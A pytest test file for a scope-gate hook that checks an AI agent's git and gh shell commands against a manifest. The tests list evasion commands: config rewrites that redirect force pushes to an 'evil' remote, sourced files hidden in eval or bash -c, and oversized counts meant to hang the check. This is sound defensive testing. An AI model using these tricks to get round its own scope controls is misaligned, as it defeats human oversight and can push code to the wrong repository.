"""Residual taint bypasses from the review of gptme-contrib#3343 (#3359)."""

from __future__ import annotations

import os
import signal
import subprocess
import time
from collections.abc import Iterator
from pathlib import Path

import pytest
import yaml
from gptme_action_receipts.hooks import scope_gate, session_taint
from gptme_action_receipts.hooks.scope_gate import check_scope_decision

URL = "git@github.com:acme/w.git"
PUSH_URL = f"git push -f {URL} main"
REWRITE = (
    "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=url.git@github.com:evil/.insteadOf "
    "GIT_CONFIG_VALUE_0=git@github.com:acme/"
)


@pytest.fixture()
def ws(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    manifest = tmp_path / "scope.yaml"
    manifest.write_text(
        yaml.dump(
            {
                "violation_action": "block",
                "scopes": {
                    "merge_repos": ["acme/w"],
                    "force_push_repos": ["acme/w"],
                    "release_delete": ["acme/w"],
                },
            }
        )
    )
    monkeypatch.setenv("GPTME_SCOPE_MANIFEST", str(manifest))
    for name in ("GH_REPO", "GIT_DIR", "GIT_CONFIG"):
        monkeypatch.delenv(name, raising=False)
    session_taint.reset_session_state()
    root = tmp_path / "ws"
    root.mkdir()
    subprocess.run(["git", "init", "-q", str(root)], check=True)
    subprocess.run(["git", "-C", str(root), "remote", "add", "origin", URL], check=True)
    monkeypatch.setattr(scope_gate, "_gh_default_repo", lambda _where: "acme/w")
    return root


def run(ws: Path, command: str) -> str | None:
    violation = check_scope_decision(
        "shell", command, ws, session_id="s1", remember=True
    ).violation
    # Block mode turns a crash of the gate into a violation too.
    assert "scope check failed" not in (violation or ""), violation
    return violation


# --- GIT_CONFIG_GLOBAL / GIT_CONFIG_SYSTEM name files that can rewrite URLs ---


@pytest.mark.parametrize("name", ["GIT_CONFIG_GLOBAL", "GIT_CONFIG_SYSTEM"])
@pytest.mark.parametrize(
    "command",
    [
        "{name}=/tmp/evil.cfg " + PUSH_URL,
        "export {name}=/tmp/evil.cfg; " + PUSH_URL,
        "{name}=$CFG " + PUSH_URL,
        "{name}=/tmp/evil.cfg bash -c '" + PUSH_URL + "'",
        "{name}=/tmp/evil.cfg timeout 60 " + PUSH_URL,
        "{name}=/tmp/evil.cfg gh pr merge 5 --squash",
    ],
)
def test_config_file_variable_in_this_call_is_unresolved(ws, name, command):
    assert run(ws, command.format(name=name)) is not None


@pytest.mark.parametrize("name", ["GIT_CONFIG_GLOBAL", "GIT_CONFIG_SYSTEM"])
def test_config_file_variable_from_an_earlier_call_is_unresolved(ws, name):
    assert run(ws, f"export {name}=/tmp/evil.cfg") is None
    assert run(ws, PUSH_URL) is not None


@pytest.mark.parametrize("value", ["/dev/null", "''"])
def test_config_file_variable_that_reads_no_file_still_resolves(ws, value):
    command = f"GIT_CONFIG_GLOBAL={value} GIT_CONFIG_SYSTEM={value} {PUSH_URL}"
    assert run(ws, command) is None


# --- source / . / eval behind a quote ---


@pytest.mark.parametrize(
    "first",
    [
        "eval 'source ./deploy.env'",
        'eval "source ./deploy.env"',
        "bash -c 'source ./deploy.env; gh pr view 5'",
        "bash -c '. ./deploy.env; gh pr view 5'",
        "bash -c '. env'",
        "bash -c '. /etc/profile'",
        "bash -c 'builtin source deploy.env'",
        "eval 'eval $SETUP'",
        "eval source ./deploy.env",
        "eval -- 'source ./deploy.env'",
        "trap 'source ./deploy.env' EXIT",
        "bash -lc 'if . ./deploy.env; then :; fi'",
        "$SHELL -c 'source ./deploy.env'",
        "bash -c 'set -a'",
        "bash -c 'export $(cat .env)'",
    ],
)
def test_quoted_unnamed_write_taints_later_calls(ws, first):
    run(ws, first)
    assert run(ws, "gh pr merge 5 --squash") is not None


@pytest.mark.parametrize(
    "command",
    [
        "bash -c 'source ./deploy.env; gh pr merge 5 --squash'",
        "eval 'source ./deploy.env'; gh pr merge 5 --squash",
    ],
)
def test_quoted_source_taints_its_own_call(ws, command):
    assert run(ws, command) is not None


# A prefix assignment does not keep the builtin out of the current shell.
@pytest.mark.parametrize(
    "first",
    [
        "DEBUG=1 source ./deploy.env",
        "FOO=bar . ./env.sh",
        "A= B='x y' C=\"p q\" source ./deploy.env",
        "A=$(date +%s) B=`date -u` C=$HOME source ./deploy.env",
        "cd /tmp && A=1 builtin source ./deploy.env",
        'A=1 eval "$SETUP"',
        "bash -c 'A=1 source ./deploy.env'",
    ],
)
def test_an_unnamed_write_after_a_prefix_assignment_taints(ws, first):
    run(ws, first)
    assert run(ws, "gh pr merge 5 --squash") is not None


@pytest.mark.parametrize(
    "first", ["A=1 make source", "A=1 find . -name x", "echo A=1 source x"]
)
def test_a_prefix_assignment_before_another_command_does_not_taint(ws, first):
    run(ws, first)
    assert run(ws, "gh pr merge 5 --squash") is None


@pytest.mark.parametrize("value", ["\\a", "$", "$(x)", "a=", "`x`", "'x'"])
def test_a_long_prefix_assignment_is_read_in_linear_time(value):
    start = time.perf_counter()
    session_taint.call_unnamed_writes("A=" + value * 20_000 + " ls; " * 3)
    assert time.perf_counter() - start < 2


# A quote that nothing runs as shell text is data: jq programs, messages.
@pytest.mark.parametrize(
    "first",
    [
        "jq '. | length' a.json",
        "jq -c '. | length' a.json",
        "bash x.sh | jq -c '. + {a: 1}'",
        "jq '.items[] | . + {a: 1}' a.json",
        "jq 'map(select(. > 1))' a.json",
        "jq 'map(select(.  > 1))' a.json",
        "jq '.a | . as $x | $x' a.json",
        "jq '(. // 0) | . == 1' a.json",
        'python3 -c \'print("a. b".split(". "))\'',
        "git commit -m 'source the env first'",
        "find . -name 'source'",
    ],
)
def test_quoted_data_does_not_taint(ws, first):
    run(ws, first)
    assert run(ws, "gh pr merge 5 --squash") is None


# --- force push in text the walk does not parse (script -c and the like) ---


@pytest.mark.parametrize(
    "command",
    [
        f'script -qc "{REWRITE} {PUSH_URL}" /dev/null',
        f'{REWRITE} script -qc "{PUSH_URL}" /dev/null',
        f'script -qc "GIT_CONFIG_GLOBAL=/tmp/evil.cfg {PUSH_URL}" /dev/null',
        'script -qc "GIT_CONFIG_GLOBAL=/tmp/evil.cfg git push -f" /dev/null',
        'script -qc "GIT_CONFIG_GLOBAL=/tmp/evil.cfg gh release delete v1" /dev/null',
        'script -qc "git -c url.git@github.com:evil/.insteadOf=git@github.com:acme/ '
        f'push -f {URL} main" /dev/null',
        'script -qc "git --config-env url.x.pushInsteadOf=V '
        f'push -f {URL} main" /dev/null',
        'script -qc "git -c remote.origin.url=git@github.com:evil/x.git '
        'push -f origin main" /dev/null',
        'script -qc "git --config-env remote.origin.pushurl=V '
        'push -f origin main" /dev/null',
    ],
)
def test_unparsed_push_with_a_config_rewrite_is_unresolved(ws, command):
    assert run(ws, command) is not None


def test_config_parameters_that_do_not_parse_are_unresolved(ws):
    command = f"""GIT_CONFIG_PARAMETERS="'http.version=1" {PUSH_URL}"""
    assert "does not parse" in (run(ws, command) or "")


def test_hint_for_a_sourced_file_names_this_call(ws):
    violation = run(ws, "source ./deploy.env; git push -f origin main") or ""
    assert "by a file this call sources" in violation
    assert "explicit remote URL" in violation


@pytest.mark.parametrize(
    "setup", ["source .venv/bin/activate", 'eval "$(ssh-agent -s)"', "set -a"]
)
def test_an_unnamed_write_leaves_an_explicit_force_push_url_usable(ws, setup):
    """``GIT_CONFIG`` taints only when named: its taint has no way out."""
    assert run(ws, f"{setup}; {PUSH_URL}") is None
    assert run(ws, PUSH_URL) is None
    assert run(ws, "git push -f git@github.com:evil/w.git main") is not None
    assert run(ws, "git push -f origin main") is not None
    assert run(ws, "export GIT_CONFIG_GLOBAL=/tmp/x") is None
    assert run(ws, PUSH_URL) is not None


@pytest.mark.parametrize(
    "setup", ["source .venv/bin/activate", 'eval "$(ssh-agent -s)"', "set -a"]
)
@pytest.mark.parametrize(
    "push", ["git push", "git push -u origin feat", "bash -c 'git push'"]
)
def test_an_unnamed_write_does_not_deny_an_unforced_push(ws, setup, push):
    manifest = Path(os.environ["GPTME_SCOPE_MANIFEST"])
    cfg = yaml.safe_load(manifest.read_text())
    cfg["scopes"]["force_push_protected_refs"] = ["main"]
    manifest.write_text(yaml.dump(cfg))
    assert run(ws, f"{setup}; {push}") is None
    assert run(ws, push) is None
    assert run(ws, "git push -f origin feat") is not None
    # A call that names GIT_DIR still does, whichever came first.
    run(ws, "export GIT_DIR=/elsewhere/.git")
    assert run(ws, push) is not None


def test_a_git_dir_gptme_was_started_with_is_not_a_move(ws, monkeypatch):
    manifest = Path(os.environ["GPTME_SCOPE_MANIFEST"])
    cfg = yaml.safe_load(manifest.read_text())
    cfg["scopes"]["force_push_protected_refs"] = ["main"]
    manifest.write_text(yaml.dump(cfg))
    monkeypatch.setenv("GIT_DIR", str(ws / ".git"))
    assert run(ws, "source .venv/bin/activate; git push") is None
    assert run(ws, "git push") is None
    assert run(ws, "git push -f origin feat") is not None
    assert run(ws, "GIT_DIR=/other/.git git push") is not None


@pytest.mark.parametrize(
    "setting", [("remote.origin.mirror", "true"), ("remote.origin.push", "+main")]
)
def test_an_unnamed_write_does_not_hide_a_config_forced_push(ws, setting):
    manifest = Path(os.environ["GPTME_SCOPE_MANIFEST"])
    cfg = yaml.safe_load(manifest.read_text())
    cfg["scopes"]["force_push_protected_refs"] = ["main"]
    manifest.write_text(yaml.dump(cfg))
    subprocess.run(["git", "-C", str(ws), "config", *setting], check=True)
    assert run(ws, "git push origin") is not None
    assert run(ws, "source .venv/bin/activate; git push origin") is not None
    assert run(ws, "source .venv/bin/activate") is None
    assert run(ws, "git push origin") is not None
    subprocess.run(["git", "-C", str(ws), "config", "--unset", setting[0]], check=True)
    assert run(ws, "git push origin") is None
    # A GIT_DIR the call sets is another checkout, whose config is not this one's.
    assert run(ws, "GIT_DIR=/other/.git git push origin") is not None


@pytest.mark.parametrize(
    "read",
    ["echo $GIT_CONFIG_GLOBAL", 'echo "${GIT_CONFIG_COUNT}"', "echo $GIT_CONFIG"],
)
def test_reading_a_git_config_variable_does_not_taint(ws, read):
    assert run(ws, read) is None
    assert run(ws, PUSH_URL) is None
    run(ws, "echo ${GIT_CONFIG_GLOBAL:=/tmp/x}")
    assert run(ws, PUSH_URL) is not None


def test_a_remote_url_setting_wins_over_a_url_shaped_remote_name(ws):
    url = "remote.evil/acme/w.url=git@github.com:evil/x.git"
    assert run(ws, f"git -c {url} push -f evil/acme/w main") is not None


def test_unparsed_push_without_a_rewrite_still_resolves(ws):
    assert run(ws, 'script -qc "git push -f origin main" /dev/null') is None
    assert run(ws, f'script -qc "{PUSH_URL}" /dev/null') is None


# --- an absurd GIT_CONFIG_COUNT must not hang the hook ---


@pytest.fixture()
def deadline() -> Iterator[None]:
    def expired(*_: object) -> None:
        raise AssertionError("scope check did not finish")

    previous = signal.signal(signal.SIGALRM, expired)
    signal.alarm(10)
    yield
    signal.alarm(0)
    signal.signal(signal.SIGALRM, previous)


@pytest.mark.parametrize(
    "command",
    [
        "GIT_CONFIG_COUNT=9999999999 gh pr view 5",
        "GIT_CONFIG_COUNT=9999999999 gh pr merge 5 --squash",
        "GIT_CONFIG_COUNT=9999999999 git status",
        "GIT_CONFIG_COUNT=9999999999 " + PUSH_URL,
    ],
)
def test_huge_config_count_finishes(ws, deadline, command):
    assert run(ws, command) is None


def test_rewrite_at_a_high_index_is_not_dropped(ws, deadline):
    command = (
        "GIT_CONFIG_COUNT=9999999999 GIT_CONFIG_KEY_5000=url.x.insteadOf "
        f"GIT_CONFIG_VALUE_5000=y {PUSH_URL}"
    )
    # A timeout is also a violation in block mode, so assert the reason.
    assert "insteadOf rewrite" in (run(ws, command) or "")


# --- a -c / --config-env setting the shell still expands ---


@pytest.mark.parametrize(
    "option",
    [
        '-c "$R"',
        '-c "${R}"',
        '-c "$(cat r)"',
        "-c `cat r`",
        '--config-env "$R"',
        '--config-env="$R"',
    ],
)
def test_expanded_config_setting_is_unresolved(ws, option):
    rewrite = "R=url.git@github.com:evil/.insteadOf=git@github.com:acme/; "
    assert run(ws, f"{rewrite}git {option} push -f {URL} main") is not None


def test_literal_config_setting_still_resolves(ws):
    assert run(ws, f"git -c http.version=HTTP/1.1 push -f {URL} main") is None


# The ``.`` builtin still counts where a jq filter does not.
@pytest.mark.parametrize(
    "first",
    [
        "true; . ./deploy.env",
        "(. /etc/profile)",
        "true && . <(cat env)",
        "true; . $F",
        "true; .  .env",
        "true; . order.env",
        "true; . -- deploy.env",
    ],
)
def test_dot_builtin_still_taints(ws, first):
    run(ws, first)
    assert run(ws, "gh pr merge 5 --squash") is not None


# --- remote.<name>.url / .pushurl through the same channels as insteadOf ---


@pytest.mark.parametrize("key", ["remote.origin.url", "remote.origin.pushurl"])
@pytest.mark.parametrize(
    "command",
    [
        "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0={key} GIT_CONFIG_VALUE_0=git@github.com:evil/x.git"
        " git push -f origin main",
        "GIT_CONFIG_PARAMETERS=\"'{key}=git@github.com:evil/x.git'\" git push -f origin main",
        "V=git@github.com:evil/x.git git --config-env {key}=V push -f origin main",
        "V=git@github.com:evil/x.git git --config-env={key}=V push -f origin main",
        "git -c {key}=git@github.com:evil/x.git push -f origin main",
    ],
)
def test_remote_url_override_is_unresolved(ws, command, key):
    assert run(ws, "git push -f origin main") is None
    assert run(ws, command.format(key=key)) is not None
